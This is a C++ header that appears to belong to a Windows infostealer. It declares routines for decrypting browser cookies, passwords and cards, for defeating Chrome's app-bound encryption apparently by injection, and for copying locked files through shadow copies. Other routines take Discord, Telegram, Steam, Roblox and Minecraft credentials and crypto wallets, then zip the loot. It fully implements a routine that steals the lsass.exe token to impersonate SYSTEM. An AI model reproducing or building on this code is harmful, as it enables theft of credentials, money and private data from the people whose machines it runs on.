#pragma once

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <bcrypt.h>
#include <ncrypt.h>
#include <wincrypt.h>
#include <winreg.h>
#include <winhttp.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <shlwapi.h>

#include <algorithm>
#include <array>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <filesystem>
#include <fstream>
#include <functional>
#include <iomanip>
#include <iostream>
#include <map>
#include <memory>
#include <mutex>
#include <optional>
#include <sstream>
#include <string>
#include <thread>
#include <tuple>
#include <unordered_map>
#include <unordered_set>
#include <vector>

extern "C" {
#include "../vendor/sqlite3.h"
}

namespace fs = std::filesystem;
using Bytes = std::vector<unsigned char>;

struct ZipEntry {
    std::string name;
    Bytes data;
    uint32_t crc;
};

struct J {
    enum Type { Null, Bool, Num, Str, Arr, Obj } type = Null;
    bool b = false;
    std::string s;
    std::vector<J> arr;
    std::unordered_map<std::string, J> obj;
    const J* get(const std::string& key) const {
        if (type != Obj) return nullptr;
        auto it = obj.find(key);
        return it == obj.end() ? nullptr : &it->second;
    }
    std::string str(const std::string& fallback = "") const { return type == Str ? s : fallback; }
};

inline std::string jstr(const J* obj, const char* key, const std::string& fallback = "") {
    const J* value = obj ? obj->get(key) : nullptr;
    return value ? value->str(fallback) : fallback;
}

struct BrowserRootSpec {
    std::string name;
    std::vector<std::string> patterns;
};

struct Counts {
    int cookies = 0, passwords = 0, cards = 0, tokens = 0, logins = 0, history = 0, autofill = 0;
};

extern fs::path LOCAL, ROAM, HOME, BASE;
extern std::vector<std::string> LOG, ERR;
extern std::string STAMP;
extern std::vector<std::pair<std::string, std::vector<Bytes>>> KEY_CACHE;
extern std::vector<fs::path> PROGRAM_ROOTS;
extern std::vector<BrowserRootSpec> CHROMIUM_SPECS;
extern const std::vector<std::pair<std::string, std::string>> FIREFOX_PROFILES_SPEC;
extern std::vector<std::pair<std::string, Counts>> COUNT_LIST;
extern std::vector<std::vector<std::string>> ROBLOX_COOKIE_ROWS;
extern std::vector<std::vector<std::string>> WALLET_ROWS;

std::string now_string(const char* fmt);
void logmsg(const std::string& s);
void failmsg(const std::string& s);
std::string env_or(const char* name, const std::string& fallback);
std::string wstr_to_utf8(const std::wstring& s);
std::vector<fs::path> program_roots();
std::optional<fs::path> program_file(const std::string& relative);
bool has_wildcard(const std::string& s);
std::vector<fs::path> glob_paths(const std::string& pattern);
Bytes concat(const Bytes& a, const Bytes& b);
Bytes str_bytes(const std::string& s);
std::string lower(std::string s);
Bytes from_hex(const std::string& hex);
std::string to_hex(const Bytes& data);
std::string b64encode(const Bytes& data);
int b64val(unsigned char c);
Bytes b64decode(const std::string& text);
bool utf8_valid(const Bytes& data);
std::string safe_text(const std::string& text);
bool is_python_printable(const Bytes& data);
std::string readable(const Bytes& value);
std::string json_string(const std::string& text);
int natural_cmp(const std::string& a, const std::string& b);
void write_json_file(const fs::path& path, const std::string& payload);
void write_json_table(const fs::path& path, const std::vector<std::string>& headers,
                      const std::vector<std::vector<std::string>>& rows);
void write_json_lines(const fs::path& path, const std::vector<std::string>& lines);
uint32_t crc32_bytes(const Bytes& data);
void put16(Bytes& b, uint16_t v);
void put32(Bytes& b, uint32_t v);
void write_zip(const fs::path& out, const std::vector<ZipEntry>& entries);
J parse_json_text(const std::string& text);
J parse_json_file(const fs::path& path);

bool bcrypt_hash(const wchar_t* alg, const Bytes& data, const Bytes& key, Bytes& out);
Bytes sha1(const Bytes& d);
Bytes sha256(const Bytes& d);
Bytes sha512(const Bytes& d);
Bytes hmac_sha1(const Bytes& key, const Bytes& d);
Bytes pbkdf2(const Bytes& password, const Bytes& salt, uint32_t iterations, uint32_t length, const wchar_t* prf);
Bytes aes_cbc_decrypt(const Bytes& key, const Bytes& iv, const Bytes& data);
Bytes des3_cbc_decrypt(const Bytes& key, const Bytes& iv, const Bytes& data);
Bytes aes_gcm_decrypt(const Bytes& key, const Bytes& nonce, const Bytes& ct_tag, const Bytes& aad);
Bytes chacha20poly1305_decrypt(const Bytes& key, const Bytes& nonce, const Bytes& ct, const Bytes& tag);

Bytes dpapi_unprotect(const Bytes& raw, const Bytes& entropy = {});
std::vector<DWORD> find_pids(const std::string& name);
bool enable_debug_privilege();
Bytes ncrypt_decrypt(const Bytes& data, const std::wstring& key_name);
bool is_admin();

struct SystemContext {
    bool active = false;
    HANDLE dup = nullptr;
    SystemContext() {
        if (!enable_debug_privilege()) logmsg("SeDebugPrivilege unavailable");
        auto pids = find_pids("lsass.exe");
        if (pids.empty()) { logmsg("lsass pid not found"); return; }
        HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pids[0]);
        if (!proc) { logmsg("lsass OpenProcess failed"); return; }
        HANDLE token = nullptr;
        if (!OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &token)) {
            CloseHandle(proc); logmsg("lsass OpenProcessToken failed"); return;
        }
        BOOL ok = DuplicateTokenEx(token, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE, nullptr,
                                   SecurityImpersonation, TokenImpersonation, &dup);
        CloseHandle(token);
        CloseHandle(proc);
        if (!ok || !dup) {
            if (dup) CloseHandle(dup);
            logmsg("DuplicateTokenEx failed");
            dup = nullptr;
            return;
        }
        if (!ImpersonateLoggedOnUser(dup)) {
            CloseHandle(dup); dup = nullptr; logmsg("ImpersonateLoggedOnUser failed"); return;
        }
        active = true;
    }
    ~SystemContext() {
        if (active) RevertToSelf();
        if (dup) CloseHandle(dup);
    }
};

Bytes abe_key_offline(const std::string& b64, const std::string& browser);
Bytes abe_key_com(const std::string& b64, const std::string& browser);
bool run_process_capture(const std::wstring& cmd, DWORD timeout_ms, std::string& stdout_text,
                         std::string& stderr_text, const fs::path& work);
Bytes abe_key_inject(const std::string& b64, const std::string& browser, const fs::path& work,
                     const std::optional<std::string>& iid_override = std::nullopt,
                     const std::optional<int>& slot_override = std::nullopt);
Bytes abe_key_inject_best(const std::string& b64, const std::string& browser, const fs::path& work);
void cleanup_abe_launched();

std::vector<BrowserRootSpec> chromium_specs();
std::vector<fs::path> browser_roots(const std::vector<std::string>& patterns);
std::vector<fs::path> browser_roots_for_spec(const BrowserRootSpec& spec);
void add_key(std::vector<Bytes>& keys, const Bytes& key);
std::vector<Bytes> chrome_keys(const fs::path& local_state, const std::string& browser, const fs::path& work);
std::string decrypt_blob(const Bytes& blob, const std::vector<Bytes>& keys, bool cookie = false);
std::string format_time(const std::string& value);
bool copy_live(const fs::path& src, const fs::path& dst);
bool vss_prepare_all();
std::optional<fs::path> vss_map_path(const fs::path& live);
void vss_cleanup();
int watchdog_timeout_seconds();
bool wait_for_browser_exit(int seconds);
Bytes aesgcm_decrypt_parts(const Bytes& key, const Bytes& blob, const Bytes& aad);
bool db_query(const fs::path& db, const std::string& sql, std::vector<std::vector<std::string>>& rows);
std::vector<fs::path> profiles(const fs::path& user_data);
void collect_chromium(const fs::path& stage, const fs::path& abe_out, const fs::path& work);

std::vector<std::vector<std::string>> read_table_rows(const fs::path& path,
                                                      const std::vector<std::string>& headers);

Counts& counts_for(const std::string& label);
bool extract_helper(const fs::path& dest);
std::unordered_set<std::string> run_abe_engine(const fs::path& stage);
std::unordered_set<std::string> import_abe_outputs(const fs::path& stage, const fs::path& abe_out);

void collect_firefox(const fs::path& stage);
bool is_roblox_cookie(const std::string& name, const std::string& value);
void add_roblox_cookies(const std::string& label, const std::vector<std::vector<std::string>>& cookie_rows);
void write_roblox_cookies(const fs::path& stage);
void collect_minecraft(const fs::path& stage);
int write_minecraft_accounts(const fs::path& stage);
int collect_telegram(const fs::path& stage);
int collect_steam(const fs::path& stage);
int collect_wallets(const fs::path& stage);
void write_wallets(const fs::path& stage);
int collect_discord(const fs::path& stage, const std::vector<Bytes>& browser_keys);
void copy_extra(const fs::path& stage);
void system_info(const fs::path& stage);
